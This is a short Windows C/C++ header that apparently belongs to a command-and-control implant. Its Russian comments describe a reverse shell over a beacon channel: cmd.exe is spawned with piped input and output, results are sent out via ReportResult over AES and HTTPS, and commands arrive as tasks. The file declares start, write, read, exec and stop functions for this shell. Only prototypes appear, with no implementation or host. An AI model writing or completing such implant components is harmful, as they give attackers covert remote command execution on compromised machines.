#pragma once
#include <windows.h>
#include "crt/Mystring.h"

// Рев-шелл поверх канала бикона: cmd.exe в отдельном процессе,
// stdin/stdout замкнуты на пайпы. Вывод уезжает через ReportResult (AES+HTTPS),
// ввод приходит как задача.

bool ShellStart();                           // спавнит cmd.exe + пайпы + читающий поток
bool ShellWrite(const char* cmd, usize len); // пишет команду в stdin шелла
bool ShellRead(MyString& out);               // забирает накопленный вывод (и чистит)
bool ShellExec(const char* cmd, usize len, MyString& out); // пишет команду и читает вывод до маркер-промпта
bool ShellIsRunning();                       // жив ли процесс
void ShellStop();                            // завершает шелл, освобождает ресурсы
